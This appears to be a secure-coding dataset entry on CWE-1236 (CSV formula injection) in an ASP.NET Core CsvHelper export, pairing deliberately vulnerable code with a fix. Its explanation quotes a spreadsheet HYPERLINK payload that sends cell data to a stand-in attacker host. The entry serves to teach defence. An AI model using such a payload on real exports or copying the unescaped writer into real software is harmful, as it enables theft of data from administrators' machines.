# CWE-1236
applicability: native
context: ASP.NET Core minimal API + CsvHelper (v29–33)

## Vulnerable
```csharp
app.MapGet("/admin/tickets.csv", async (AppDb db) =>
{
    var tickets = await db.Tickets.OrderBy(t => t.Id)
        .Select(t => new { t.Id, t.CustomerEmail, t.Subject, t.RefundAmount })
        .ToListAsync();

    using var text = new StringWriter();
>>>     using (var csv = new CsvWriter(text, CultureInfo.InvariantCulture))
    {
        csv.WriteRecords(tickets);
    }
    return Results.File(Encoding.UTF8.GetBytes(text.ToString()), "text/csv", "tickets.csv");
}).RequireAuthorization("Admin");
```

## Secure
```csharp
+++ var csvConfig = new CsvConfiguration(CultureInfo.InvariantCulture)
+++ {
+++     InjectionOptions = InjectionOptions.Escape, // ' in front of = @ + - tab CR
+++ };

app.MapGet("/admin/tickets.csv", async (AppDb db) =>
{
    var tickets = await db.Tickets.OrderBy(t => t.Id)
        .Select(t => new { t.Id, t.CustomerEmail, t.Subject, t.RefundAmount })
        .ToListAsync();

    using var text = new StringWriter();
+++     using (var csv = new CsvWriter(text, csvConfig))
    {
        csv.WriteRecords(tickets);
    }
    return Results.File(Encoding.UTF8.GetBytes(text.ToString()), "text/csv", "tickets.csv");
}).RequireAuthorization("Admin");
```

## Why
CsvHelper's injection protection is off by default (`InjectionOptions.None`), so the ticket subject a customer typed, for example `=HYPERLINK("https://evil.example/?d="&B2&B3,"Open")`, is written as it is. It becomes a working formula on the admin's computer as soon as they open the export.

## Fix
`InjectionOptions.Escape` makes CsvHelper put `'` in front of any field that starts with one of its `InjectionCharacters` (`=`, `@`, `+`, `-`, tab and CR by default) and quote it, so the spreadsheet shows it as text. In versions 29–33 the check runs on every field after it has been converted to text, so a negative `RefundAmount` is written as `'-12.50` and becomes text too. CsvHelper 34 (`Injection = CsvInjection.Escape` on `CsvWriterOptions`) checks only text values and leaves numbers alone, so there negative amounts stay numeric.
